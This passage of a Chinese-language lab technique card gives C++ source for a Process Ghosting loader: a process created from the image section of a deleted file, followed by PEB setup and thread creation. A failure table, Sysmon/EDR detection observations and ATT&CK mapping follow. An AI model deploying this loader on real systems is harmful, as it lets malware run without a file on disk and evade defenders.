        LOG(ERROR, "process.created", rc, "NtCreateProcessEx failed", e); return rc;  // 记录 process.created 失败事件，无子进程产生
    }  // 返回失败码
    HandleGuard hProcess; hProcess.set(hProcessRaw, api.Close);  // 用 HandleGuard 接管进程句柄
    LOG(INFO, "process.created", 0, "process created from section", nullptr);  // 记录 process.created 成功事件

    // 6) 读取子进程 PEB，计算入口 = ImageBaseAddress + AddressOfEntryPoint。
    MY_PROCESS_BASIC_INFORMATION pbi = {}; ULONG ret = 0;  // PBI 与返回长度
    st = api.QueryInformationProcess(hProcess.h, 0, &pbi, sizeof(pbi), &ret);  // 查询子进程 ProcessBasicInformation(0) 取 PebBaseAddress
    MY_PEB childPeb = {}; SIZE_T rd = 0;  // 只读取子进程 PEB 前 0x28 字节（含 ImageBaseAddress），rd 接收实读长度
    if (NT_SUCCESS(st) && pbi.PebBaseAddress) {  // 查询成功且 PEB 地址非空时才读取 PEB
        st = api.ReadVirtualMemory(hProcess.h, pbi.PebBaseAddress, &childPeb, sizeof(childPeb), &rd);  // 从子进程 PEB 读取 ImageBaseAddress
    }  // 条件分支结束
    if (!NT_SUCCESS(st) || rd != sizeof(childPeb) || !childPeb.ImageBaseAddress) {  // 任一失败、短读或 ImageBaseAddress 为空均视为无法定位入口
        int rc; const char* e; classifyNt(st, rc, e);  // 获取 rc 与短码
        TerminateProcess(hProcess.h, 1); WaitForSingleObject(hProcess.h, 5000);  // 进程已建立但尚未创建初始线程：终止并等待回收自建子进程
        LOG(ERROR, "peb.read", rc, "child PEB ImageBaseAddress read failed", e); return rc;  // 记录 peb.read 失败事件并返回
    }  // 失败路径结束
    PVOID entry = (PVOID)((uintptr_t)childPeb.ImageBaseAddress + pe.entryRva);  // 入口 = 子进程 PEB 的映像加载基址 + PE 可选头 AddressOfEntryPoint（而非首选 ImageBase）
    LOG(INFO, "peb.read", 0, "child PEB read; entry computed");  // 记录 peb.read 成功事件与入口计算结果

    std::string perr;  // 接收 setupParams 的错误文本
    if (!setupParams(api, hProcess.h, pbi.PebBaseAddress, payloadFull, perr)) {  // 构造归一化参数块并更新子进程 PEB.ProcessParameters
        TerminateProcess(hProcess.h, 1); WaitForSingleObject(hProcess.h, 5000);  // 参数复制失败：终止自建子进程并等待回收，不创建线程
        LOG(ERROR, "params.ready", 2, "process parameters setup failed", perr.c_str()); return 2;  // 记录 params.ready 失败事件并返回 2（E_INTERNAL）
    }  // 参数失败路径结束
    LOG(INFO, "params.ready", 0, "normalized process parameters copied to PEB");  // 记录 params.ready 成功事件

    // 7) 初始线程：StartRoutine 是 PE 入口地址，Argument 为空，CRT 从 PEB 取参数。
    HANDLE hThreadRaw = nullptr;  // 初始线程句柄为空
    st = api.CreateThreadEx(&hThreadRaw, THREAD_ALL_ACCESS, nullptr, hProcess.h, entry,  // 以 PE 入口为 StartRoutine、Argument 为空创建唯一初始线程
        nullptr, 0, 0, 0, 0, nullptr);  // 其余参数（对象属性、栈/堆大小、flags、CreateSuspended）均为默认
    if (!NT_SUCCESS(st)) {  // 创建失败按 NTSTATUS 分类
        int rc; const char* e; classifyNt(st, rc, e);  // 获取 rc 与短码
        TerminateProcess(hProcess.h, 1); WaitForSingleObject(hProcess.h, 5000);  // 线程创建失败：终止自建子进程并等待回收
        LOG(ERROR, "thread.created", rc, "NtCreateThreadEx failed", e); return rc;  // 记录 thread.created 失败事件并返回
    }  // 线程创建失败路径结束
    HandleGuard hThread; hThread.set(hThreadRaw, api.Close);  // 用 HandleGuard 接管线程句柄
    LOG(INFO, "thread.created", 0, "initial thread created");  // 记录 thread.created 成功事件

    // 8) 等待自备测试进程退出并读退出码；超时则终止自建子进程。
    DWORD wait = WaitForSingleObject(hProcess.h, cfg.waitMs);  // 最多等待 cfg.waitMs 毫秒
    if (wait == WAIT_TIMEOUT) {  // 超时分支：终止自建子进程并回收
        TerminateProcess(hProcess.h, 1); WaitForSingleObject(hProcess.h, 5000);  // 退出码 1 仅作标记；随后最多等 5 秒回收
        LOG(WARN, "terminate.ok", 2, "wait timed out; ghost process terminated", "E_TIMEOUT");  // 记 WARN terminate.ok，短码 E_TIMEOUT 并返回 2
        return 2;  // 超时返回
    }  // 等待失败（非 WAIT_OBJECT_0 也非超时）归 E_INTERNAL(2)
    if (wait != WAIT_OBJECT_0) { LOG(ERROR, "process.exited", 2, "WaitForSingleObject failed", "E_INTERNAL"); return 2; }  // 读取子进程退出码
    DWORD code = 0;  // 退出码变量
    if (!GetExitCodeProcess(hProcess.h, &code)) { LOG(ERROR, "process.exited", 2, "GetExitCodeProcess failed", "E_INTERNAL"); return 2; }  // 读取失败归 E_INTERNAL(2)
    if (code != 0) { LOG(ERROR, "process.exited", 2, "ghost process exited nonzero", "E_INTERNAL"); return 2; }  // 自备测试进程返回非 0 归 E_INTERNAL(2)（常见于参数块缺失或 CRT 初始化异常）
    LOG(INFO, "process.exited", 0, "ghost process exited: exit_code=0");  // 记录 process.exited 成功事件（exit_code=0）
    return 0;  // 返回 0；作用域内 HandleGuard 按 hThread -> hProcess -> hSection 逆序关闭句柄
}
```
条件：见卡头前提；本段另需系统临时目录可写且位于 NTFS 卷，对自建临时文件具备 `DELETE` 权限，`--disposition ex` 还需系统支持 `FileDispositionInformationEx`；仅对自建子进程操作。
检测/噪声：一次成功运行产生 Sysmon 11/23/26 的临时文件创建与删除、由 `NtCreateProcessEx(Section)` 创建且磁盘无对应文件的进程、对子进程 `PEB`/参数块的写入以及 `NtCreateThreadEx` 初始线程；详见「对应检测观测」。

### 10. 程序入口：命令行解析、四层配置合并与分派

`wmain` 解析 `--help`/`--payload`/`--config`/`--log-level`/`--wait-ms`/`--disposition`/`--selftest`，按「命令行 > `CSKF_*` 环境变量 > JSON > 编译期默认宏」合并三处占位符并校验配置入口路径、JSON 语法与字段类型、路径护栏、日志级别及 `<PAYLOAD_PE>` 显式来源，随后读取并校验 PE 头，按 `--selftest` 分派到离线自检或 `runGhost`。输入为宽字符 `argc`/`argv`，返回 0（帮助、自检或成功）、1（`E_ARG`/`E_NOT_FOUND`）、2（`E_INTERNAL`/`E_TIMEOUT`）或 3（`E_JSON`/`E_VERIFY`）；各失败分支均写 `fatal` 日志且不创建临时文件或进程。

```cpp
// ProcessGhosting.cpp 第 10/10 段：程序入口：命令行解析、四层配置合并与分派
// wmain：程序入口。解析命令行并按「命令行 > CSKF_* > JSON > 编译宏」合并三处占位符与路径护栏，
// 读取并校验 PE 头，再按 --selftest 分派到离线自检或 runGhost。输入宽字符 argc/argv，
// 返回 0（--help/自检/成功）、1（E_ARG/E_NOT_FOUND）、2（E_INTERNAL/E_TIMEOUT）或 3（E_JSON/E_VERIFY）；
// 任一失败分支均写 fatal 日志，合并与校验阶段不创建临时文件或进程。
int wmain(int argc, wchar_t** argv) {
    Config cfg;  // 合并后的配置
    std::string cliPayload, cliConfig, cliLevel;  // 命令行选项缓存（UTF-8）
    bool cliPayloadSet = false, cliConfigSet = false, cliLevelSet = false;  // 显式命令行来源标记

    // 命令行解析：未知参数、缺值或语法错误 → 1 (E_ARG)
    for (int i = 1; i < argc; ++i) {  // 从第一个参数开始扫描
        std::wstring a = argv[i];  // 当前选项副本，便于比较与拼接错误文本
// needVal lambda：读取当前选项的下一个宽字符参数并转 UTF-8 写入 dst，同时置位 set 标记；
// 按引用捕获循环下标 i，成功时前移 i 跳过已消费的值；缺值或空串返回 false，由调用方归 E_ARG。
        auto needVal = [&](std::string& dst, bool& set) -> bool {
            if (i + 1 >= argc) return false;  // 缺值直接拒绝，由调用方写 fatal
            dst = wideToUtf8(argv[++i]); set = true; return !dst.empty();  // 转 UTF-8 并标记显式来源；空串视为非法值
        };  // 返回是否成功取得非空选项值
        if (a == L"--help") {  // --help：打印用法后退出 0，不校验配置与路径
            std::printf("ProcessGhosting (R-C2X-21) -- lab only\n"  // 用法文本列出本卡全部选项与隔离靶场边界
                "  --payload <PE>  --config <json>  --log-level DEBUG|INFO|WARN|ERROR\n"  // 参数取值范围说明
                "  --wait-ms 1000..600000  --disposition classic|ex  --selftest\n");  // --selftest 说明
            return 0;  // 帮助路径成功退出
        } else if (a == L"--payload") { if (!needVal(cliPayload, cliPayloadSet)) { LOG(ERROR, "fatal", 1, "bad --payload", "E_ARG"); return 1; } }  // --payload 设置 <PAYLOAD_PE> 的命令行值
        else if (a == L"--config") { if (!needVal(cliConfig, cliConfigSet)) { LOG(ERROR, "fatal", 1, "bad --config", "E_ARG"); return 1; } }  // --config 设置 <CONFIG_FILE> 的命令行值
        else if (a == L"--log-level") { if (!needVal(cliLevel, cliLevelSet)) { LOG(ERROR, "fatal", 1, "bad --log-level", "E_ARG"); return 1; } }  // --log-level 设置 <LOG_LEVEL> 的命令行值
        else if (a == L"--wait-ms") {  // --wait-ms 只接受纯十进制整数
            if (i + 1 >= argc) { LOG(ERROR, "fatal", 1, "missing --wait-ms", "E_ARG"); return 1; }  // 缺值归 E_ARG
            std::wstring v = argv[++i]; wchar_t* end = nullptr;  // 取下一个参数并准备 wcstoul 解析
            unsigned long n = wcstoul(v.c_str(), &end, 10);  // wcstoul 以 10 为基数解析，end 指向首个非数字字符
            if (*end || n < 1000 || n > 600000) { LOG(ERROR, "fatal", 1, "invalid --wait-ms", "E_ARG"); return 1; }  // 拒绝尾随非数字或超出 1000..600000 毫秒
            cfg.waitMs = (DWORD)n;  // 写入等待超时毫秒数
        } else if (a == L"--disposition") {  // --disposition 选择删除挂起信息类
            if (i + 1 >= argc) { LOG(ERROR, "fatal", 1, "missing --disposition", "E_ARG"); return 1; }  // 缺值归 E_ARG
            std::wstring v = argv[++i];  // 取下一个参数
            if (v == L"classic") cfg.dispositionEx = 0;  // classic：FileDispositionInformation(13)
            else if (v == L"ex") cfg.dispositionEx = 1;  // ex：FileDispositionInformationEx(64)
            else { LOG(ERROR, "fatal", 1, "invalid --disposition", "E_ARG"); return 1; }  // 其他值归 E_ARG
        } else if (a == L"--selftest") cfg.selftest = true;  // --selftest：仅离线校验，不创建临时文件或进程
        else { LOG(ERROR, "fatal", 1, "unknown argument", "E_ARG"); return 1; }  // 未知参数一律归 E_ARG
    }  // 命令行解析结束

    // 配置入口路径：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT
    std::string cfgPath = CSKF_CONFIG_DEFAULT;  // 默认取编译期宏（入口占位符）
    if (cliConfigSet) { cfgPath = cliConfig; cfg.configExplicit = true; }  // --config 优先级最高并标记显式
    else if (const wchar_t* e = _wgetenv(L"CSKF_CONFIG")) { if (*e) { cfgPath = wideToUtf8(e); cfg.configExplicit = true; } }  // 其次 CSKF_CONFIG 环境变量（非空才生效）
    std::wstring cfgFull; std::string guardErr;  // 规范化路径、错误文本
    if (!pathGuard(utf8ToWide(cfgPath), cfgFull, guardErr)) { LOG(ERROR, "fatal", 1, "invalid config path", "E_ARG"); return 1; }  // 配置入口路径同样受长度/穿越/系统目录护栏约束
    LOG(INFO, "config.load", 0, "resolving config");  // 记录 config.load

    // JSON 层：显式路径不存在 → 1 (E_ARG)；默认路径不存在则跳过；非法 JSON → 3 (E_JSON)
    std::string jsonPayload, jsonLevel; size_t unknownCount = 0;  // 缓存 JSON 层字段与未知字段计数
    bool jsonHasPayload = false, jsonHasLevel = false;  // 记录 JSON 中是否出现本卡字段
    std::ifstream cf(cfgFull, std::ios::binary);  // 二进制模式打开配置入口
    if (cf) {  // 文件存在才读取 JSON 层
        std::vector<uint8_t> raw((std::istreambuf_iterator<char>(cf)), std::istreambuf_iterator<char>());  // 一次读入全部字节
        if (raw.size() > (1u << 20)) { LOG(ERROR, "fatal", 3, "config > 1 MiB", "E_JSON"); return 3; }  // 超过 1 MiB 归 E_JSON(3)
        std::string text((const char*)raw.data(), raw.size());  // 按字节构造文本
        if (text.size() >= 3 && (unsigned char)text[0] == 0xEF && (unsigned char)text[1] == 0xBB && (unsigned char)text[2] == 0xBF) {  // 拒绝 UTF-8 BOM（EF BB BF），归 E_JSON(3)
            LOG(ERROR, "fatal", 3, "config has UTF-8 BOM", "E_JSON"); return 3;  // 记录 BOM 错误并返回 3
        }
        std::wstring check = utf8ToWide(text);  // 用 utf8ToWide 做完整 UTF-8 合法性校验
        if (check.empty() && !text.empty()) { LOG(ERROR, "fatal", 3, "config is not valid UTF-8", "E_JSON"); return 3; }  // 非空文本转换失败即非法 UTF-8，归 E_JSON(3)
        JVal root; JsonParser jp(text);  // 解析 JSON 值树
        if (!jp.parse(root) || root.type != JVal::Object) { LOG(ERROR, "fatal", 3, "invalid JSON config", "E_JSON"); return 3; }  // 语法错误或顶层非对象归 E_JSON(3)
        auto it = root.obj.find("payload_pe");  // 查找 <PAYLOAD_PE> 对应字段 payload_pe
        if (it != root.obj.end()) {  // 字段存在时检查类型
            if (it->second.type != JVal::String) { LOG(ERROR, "fatal", 3, "payload_pe type mismatch", "E_VERIFY"); return 3; }  // 非字符串类型归 E_VERIFY(3)，不打印字段值
            jsonPayload = it->second.str; jsonHasPayload = true;  // 取字符串值并标记 JSON 层已提供
        }  // 字段分支结束
        it = root.obj.find("log_level");  // 查找 <LOG_LEVEL> 对应字段 log_level
        if (it != root.obj.end()) {  // 字段存在时检查类型
            if (it->second.type != JVal::String) { LOG(ERROR, "fatal", 3, "log_level type mismatch", "E_VERIFY"); return 3; }  // 非字符串类型归 E_VERIFY(3)
            jsonLevel = it->second.str; jsonHasLevel = true;  // 取字符串值并标记 JSON 层已提供
        }  // 字段分支结束
        unknownCount = root.obj.size() - (size_t)jsonHasPayload - (size_t)jsonHasLevel;  // 未知字段只计数，不打印字段名与值
    } else if (cfg.configExplicit) {  // 未打开配置文件分支
        LOG(ERROR, "fatal", 1, "explicit config not found", "E_ARG"); return 1;  // 显式 --config/CSKF_CONFIG 指向的文件不存在归 E_ARG(1)
    }  // 配置读取结束

    // 四层合并：命令行 > 环境变量 > JSON > 编译宏
    std::string payload = CSKF_PAYLOAD_PE_DEFAULT, level = CSKF_LOG_LEVEL_DEFAULT;  // 最低优先级为编译期默认宏
    bool payloadExplicit = false;  // 标记 <PAYLOAD_PE> 是否来自显式来源
    if (jsonHasPayload && !jsonPayload.empty()) { payload = jsonPayload; payloadExplicit = true; }  // JSON 层：非空字符串覆盖默认值
    if (const char* e = std::getenv("CSKF_PAYLOAD_PE")) { if (*e) { payload = e; payloadExplicit = true; } }  // 环境变量层：非空 CSKF_PAYLOAD_PE 覆盖 JSON
    if (cliPayloadSet) { payload = cliPayload; payloadExplicit = true; }  // 命令行层：最高优先级，覆盖前两层
    if (jsonHasLevel && !jsonLevel.empty()) level = jsonLevel;  // JSON 层设置日志级别
    if (const char* e = std::getenv("CSKF_LOG_LEVEL")) { if (*e) level = e; }  // 环境变量层设置日志级别
    if (cliLevelSet) level = cliLevel;  // 命令行层设置日志级别
    g_minLevel = parseLevel(level);  // 解析并更新全局日志阈值
    if (g_minLevel < 0) { LOG(ERROR, "fatal", 1, "invalid log level", "E_ARG"); return 1; }  // 非法级别归 E_ARG(1)
    if (unknownCount) LOG(WARN, "config.unknown", 0, "unknown JSON fields ignored: " + std::to_string(unknownCount));  // 未知 JSON 字段只记一次计数 WARN

    if (!payloadExplicit) { LOG(ERROR, "fatal", 1, "payload must come from CLI/env/JSON", "E_ARG"); return 1; }  // 只有编译期默认值可用时拒绝运行（E_ARG）
    std::wstring payloadFull;  // 规范化 UTF-16 载荷路径
    if (!pathGuard(utf8ToWide(payload), payloadFull, guardErr)) {  // 路径护栏：长度、穿越、UNC、系统目录/Program Files
        LOG(ERROR, "fatal", 1, "payload path rejected by guardrail", "E_ARG"); return 1;  // 护栏命中归 E_ARG(1)
    }
    LOG(INFO, "config.loaded", 0, "config merged: disposition=" + std::string(cfg.dispositionEx ? "ex" : "classic") +  // 记录 config.loaded：仅输出合并后的选项摘要，不打印配置原文
        " wait_ms=" + std::to_string(cfg.waitMs) + " log_level=" + level);  // 摘要含 disposition、wait_ms 与 log_level

// 读取自备 PE 并做纯内存头校验：失败在此返回，不创建临时文件或进程。
    std::vector<uint8_t> payloadBytes; PeInfo pe = {}; int rc = 0; std::string err;  // 字节缓冲、PeInfo、退出码与错误文本
    if (!fileToBytes(payloadFull, 64ull << 20, payloadBytes, rc, err)) { LOG(ERROR, "fatal", rc, "payload read failed", err.c_str()); return rc; }  // 读取自备 PE，失败按 rc(1/3) 写 fatal 并返回
    if (!validatePe(payloadBytes, pe, err)) { LOG(ERROR, "fatal", 3, "PE header validation failed", err.c_str()); return 3; }  // PE 头校验，失败归 E_VERIFY(3)
    LOG(INFO, "pe.checked", 0, "PE32+ AMD64 verified: sections=" + std::to_string(pe.numSections));  // 记录 pe.checked 与节数

// --selftest：只输出样例日志行并返回 0，不创建临时文件、不调用任何 Nt* 进程/节 API。
    if (cfg.selftest) {  // --selftest：输出三条样例日志行后返回 0
        LOG(INFO, "selftest.begin", 0, "selftest started; no file or process created");  // 明确声明不创建文件或进程
        LOG(INFO, "selftest.log", 0, "sample stderr JSON Lines emitted");  // 样例日志行，便于核对 stderr 重定向
        LOG(INFO, "selftest.ok", 0, "selftest passed");  // 自检通过
        return 0;  // 自检返回 0
    }
    return runGhost(cfg, payloadBytes, pe, payloadFull);  // 进入主流程，返回值 0..4 原样透传
}
```
条件：见卡头前提；本段另需控制台或 `stderr` 可写以输出用法与日志；正式运行须由命令行、环境变量或 JSON 显式提供 `<PAYLOAD_PE>`，且 `--wait-ms` 在 1000..600000 之间。
检测/噪声：工具进程启动会产生 Sysmon 1/4688，命令行含 `--payload`/`--disposition`/`--wait-ms` 等参数；`stderr` 上的 JSON Lines 事件可与子进程 PID 及主机遥测对齐，`--help` 与参数错误分支不创建子进程或临时文件。

## 预期行为与失败分支

正常链路：`wmain` 解析命令行并按 `命令行 > CSKF_* > JSON > 编译宏` 合并配置与路径护栏（`config.loaded`）→ 读取并校验 `<PAYLOAD_PE>` 的 DOS/NT 签名、PE32+/AMD64、节表、`SizeOfImage` 与空导入/TLS/CLR 目录（`pe.checked`）→ `NtCreateFile` 在临时目录创建带 `DELETE` 权限的文件（`file.created`）→ `NtWriteFile` 写入 PE（`file.written`）→ `NtSetInformationFile(FileDispositionInformation)` 置删除挂起（`file.disposition`）→ `NtCreateSection(SEC_IMAGE)`（`section.created`）→ `NtClose` 关闭文件句柄完成删除（`file.deleted`）→ `NtCreateProcessEx(Section)`（`process.created`）→ 读子进程 PEB 计算入口（`peb.read`）→ 复制归一化 `RTL_USER_PROCESS_PARAMETERS` 与环境块并更新 `PEB.ProcessParameters`（`params.ready`）→ `NtCreateThreadEx`（`thread.created`）→ `WaitForSingleObject` + `GetExitCodeProcess`（`process.exited`）→ 守卫按序关闭线程、进程、节句柄，退出 0；自备测试进程返回非 0 时退 2（`E_INTERNAL`）。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 命令行未知参数、缺值、`--wait-ms` 非整数或越界、`--disposition` 非法 | 合并阶段拒绝，不创建临时文件或进程 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在、超 260 字符或含 `..`/UNC | 合并阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、重复键、顶层非对象、非 UTF-8、超 1 MiB 或尾随内容 | 读配置阶段拒绝 | 3 | `E_JSON`（`fatal`） |
| JSON `payload_pe`/`log_level` 类型不符 | 合并阶段拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 未显式提供 `<PAYLOAD_PE>`，仅靠编译期默认值 | 校验阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| `<PAYLOAD_PE>` 位于系统目录、Windows 目录或 Program Files，或超 64 MiB | 护栏/读取阶段拒绝 | 1 或 3 | `E_ARG` / `E_VERIFY`（`fatal`） |
| DOS/NT 签名错误、非 PE32+/AMD64、DLL、`SizeOfImage` 不合理、节表越界 | PE 头校验拒绝，不创建临时文件 | 3 | `E_VERIFY`（`fatal`） |
| `<PAYLOAD_PE>` 导入/延迟导入/CLR/TLS 目录非空 | 拒绝并提示需无外部导入的最小测试 PE | 3 | `E_VERIFY`（`fatal`） |
| `NtCreateFile` 返回 `STATUS_ACCESS_DENIED` / `STATUS_SHARING_VIOLATION` | 不产生临时文件 | 4 | `E_PERM`（`file.created`） |
| `NtWriteFile` 失败或短写 | 删除临时文件并关闭句柄 | 3 或 4 | `E_VERIFY` / `E_PERM`（`file.written`） |
| `NtSetInformationFile` 返回 `STATUS_CANNOT_DELETE (0xC0000121)` 或 `STATUS_DELETE_PENDING (0xC0000056)` | 删除临时文件并关闭句柄，不建节 | 3 | `E_VERIFY`（`file.disposition`） |
| `NtCreateSection(SEC_IMAGE)` 返回 `STATUS_INVALID_IMAGE_FORMAT (0xC000007B)` 等 | 尝试以 `DeleteFile=FALSE` 撤销删除挂起，删除临时文件并关闭句柄 | 3 或 4 | `E_VERIFY` / `E_PERM`（`section.created`） |
| `NtCreateProcessEx` 返回 `STATUS_IMAGE_MACHINE_TYPE_MISMATCH (0xC0000454)` 或其他失败 | 关闭 `hSection`；无子进程产生 | 3 或按错误分类 | `E_VERIFY` / `E_INTERNAL`（`process.created`） |
| 子进程 PEB 读取失败或 `ImageBaseAddress` 为空 | `TerminateProcess` 自建子进程并等待回收，关闭 `hSection` | 2 或 4 | `E_INTERNAL` / `E_PERM`（`peb.read`） |
| `RtlCreateProcessParametersEx` 失败或参数/环境块无法在原地址分配 | 终止自建子进程；归一化参数不能换地址重试 | 2 | `E_INTERNAL`（`params.ready`） |
| `NtCreateThreadEx` 失败 | 终止自建子进程并等待回收，关闭 `hSection` | 2 或 4 | `E_INTERNAL` / `E_PERM`（`thread.created`） |
| `WaitForSingleObject` 超时或失败 | 记 WARN，`TerminateProcess` 自建子进程并等待回收 | 2 | `E_TIMEOUT` / `E_INTERNAL`（`terminate.ok`） |
| 子进程退出码非 0（常见于参数块缺失或 CRT 初始化异常） | 记录 `process.exited` 及非零判定，关闭句柄 | 2 | `E_INTERNAL` |
| `--disposition ex` 在不支持 `FileDispositionInformationEx` 的系统上调用 | 置位阶段失败，按 NTSTATUS 分类退出并清理临时文件 | 3 或 4 | `E_VERIFY` / `E_PERM`（`file.disposition`） |
| `--selftest` | 只校验配置、路径与 PE 头并输出样例日志行，不创建临时文件或进程 | 0/1/3 | `selftest.begin`/`selftest.log`/`selftest.ok` |

## 对应检测观测

以下观测点按 Microsoft Learn、Sysinternals Sysmon 说明、Elastic 对 Process Ghosting 的分析与库内检测资料整理；本卡只做静态撰写与核对，未编译、未运行注入代码，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命名以 `sysmon64 -s` 输出和部署配置为准，命中条件与阈值需在隔离靶场核对后回填。

库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 的 Process Ghosting 行（`NtSetInformationFile`、`NtCreateSection`、`NtCreateProcessEx` 为核心调用，4688 缺失或父子关系错乱，Event ID 25/11 的适用边界）、[机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md) 第 3.3 节、[进程幽灵化-hollowing 家族拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)、[上游 process_ghosting README](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/README.md)（载荷为未命名 `MEM_IMAGE`、`GetProcessImageFileName` 返回空串、无 RWX、仅新进程）、[上游 process_env.cpp](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/process_env.cpp)（归一化参数按原地址复制与 `PEB.ProcessParameters` 更新）、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md)。

- **内核/EDR 进程创建遥测（核心判据）**：`PsSetCreateProcessNotifyRoutineEx` 的 `PS_CREATE_NOTIFY_INFO` 在首个线程创建时触发，此时临时文件已删除。回调中 `FileObject` 指向已删除文件，`FileOpenNameAvailable` 常为 0（具体取值与 `ImageFileName`、`CommandLine` 填充随版本与 EDR 实现变化，写卡时回填）；按 PID 调 `QueryFullProcessImageNameW` / `GetProcessImageFileName` 常得到空串或无法解析的路径。EDR 侧建议以「进程创建回调的 `FileObject` 无有效磁盘路径 / 文件已删」与「`NtCreateProcessEx(SectionHandle != NULL)`」关联判定，库内 [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 将 `SectionHandle` 非空列为该项核心特征。Elastic Security 在进程创建事件中通过检查 `FILE_OBJECT` 异常报告 `process.Ext.defense_evasions`（字段枚举与版本写卡时回填）。
- **磁盘无可执行文件对应与文件侧事件**：临时目录在短时间内出现 `cskf-ghost-*.tmp` 写入并随即删除。Sysmon 事件 ID 11（FileCreate）可记录 `UtcTime`、`ProcessGuid`、`ProcessId`、`Image`、`TargetFilename`、`CreationUtcTime`，配置见 [11_file_create/include_executables.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/11_file_create/include_executables.xml)；事件 ID 23（FileDelete，记录 `TargetFilename`、`User`）与 26（FileDeleteDetected，记录 `TargetFilename`、`Hashes`）是否因删除挂起而触发，取决于 Sysmon 版本与包含/排除规则，写卡时回填；库内示例见 [23_file_delete/include_user_writable_folders.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/23_file_delete/include_user_writable_folders.xml) 与 [26_file_delete_detected/include_user_writable_folders.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/26_file_delete_detected/include_user_writable_folders.xml)。删除后按路径打开文件返回 `STATUS_FILE_DELETED (0xC0000123)`，删除挂起期间外部打开返回 `STATUS_DELETE_PENDING (0xC0000056)`；同时进程 `PEB.ProcessParameters.ImagePathName` / `CommandLine` 指向不存在的路径，是内存侧与磁盘侧交叉核对的切入点。
- **Sysmon 事件 ID 1（ProcessCreate）与安全日志 4688**：本卡工具进程会产生 Sysmon 1 与 4688，`CommandLine` 含 `--payload`、`--wait-ms`、`--disposition`；Ghost 子进程由 `NtCreateProcessEx` 创建，不走 `CreateProcessW`，4688 与 Sysmon 1 对它的记录情况（缺失、Image 为空或父子关系错乱）按 Windows 版本与 Sysmon 配置写卡时回填。库内 [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md) 与 [1_process_creation/include_all.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/1_process_creation/include_all.xml) 记录事件字段与全量采集配置。
- **Sysmon 事件 ID 8（CreateRemoteThread）、10（ProcessAccess）、25（ProcessTampering）与 7（ImageLoaded）**：本链用 `NtCreateThreadEx` 在自建进程中创建初始线程，Sysmon 8 是否覆盖该调用在不同版本上存在差异，写卡时回填；对子进程 PEB 与参数块的 `NtWriteVirtualMemory` 可能对应 Sysmon 10（`SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`），实际字段表现写卡时回填；本链不调用 `NtUnmapViewOfSection`、也不在进程创建后覆写映像，因此通常不产生 Sysmon 25（ProcessTampering，`RuleName`、`UtcTime`、`ProcessGuid`、`ProcessId`、`Image`、`Type`），是否触发写卡时回填；载荷未由加载器正常加载，Sysmon 7 是否出现对应 `ImageLoaded` 写卡时回填。库内 [25_process_tampering/include_all.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/25_process_tampering/include_all.xml) 与 [8_create_remote_thread/include_all.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/8_create_remote_thread/include_all.xml)、[10_process_access/include_possible_dll_injection.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/10_process_access/include_possible_dll_injection.xml) 供配置对照。
- **内存与 ETW-TI 侧遥测**：载荷在子进程中表现为未关联文件名的 `MEM_IMAGE` 节（非私有 RWX 页），并作为主模块连入 PEB；内存取证可对照 VAD 的 `MEM_IMAGE` 名称为空、`GetProcessImageFileName` 为空与进程命令行指向不存在文件这三项特征。具备内核回调或 `Microsoft-Windows-Threat-Intelligence` 专用消费者能力的 EDR 可观测 `NtSetInformationFile`、`NtCreateSection(SEC_IMAGE)`、`NtCreateProcessEx`、`NtWriteVirtualMemory`、`NtCreateThreadEx` 序列；普通 Sysmon/ETW 会话收不到 ETW-TI。SIGMA 规则与具体字段阈值：**写卡时回填**（未在本机实测）。
- **ATT&CK 回填**：父技术 `T1055`（Process Injection，战术 Stealth/TA0005、Privilege Escalation/TA0004，[官方页](https://attack.mitre.org/techniques/T1055/)）；同家族相关子技术 `T1055.012`（Process Hollowing，[官方页](https://attack.mitre.org/techniques/T1055/012/)）与 `T1055.013`（Process Doppelgänging，[官方页](https://attack.mitre.org/techniques/T1055/013/)，其检测策略 AN1501/DET0544 涉及 `NtCreateProcessEx` + `NtCreateThreadEx` 组合）。MITRE ATT&CK v20（2026-12-22 核对）的 T1055 子技术列表中未单列 Process Ghosting，专属子技术 ID：**写卡时回填**。

## 清理与回滚

- 程序内清理：置删除挂起后若 `NtCreateSection` 失败，先以 `DeleteFile = FALSE` 撤销挂起、`Close` 句柄并 `DeleteFileW` 删除临时文件；`NtCreateProcessEx` 之后若任一后续步骤失败或等待超时，调用 `TerminateProcess(hProcess, 1)` + `WaitForSingleObject(hProcess, 5000)` 结束自建子进程；`HandleGuard` 按逆序关闭 `hThread`、`hProcess`、`hSection`。编译产生的可执行文件不提交入库。
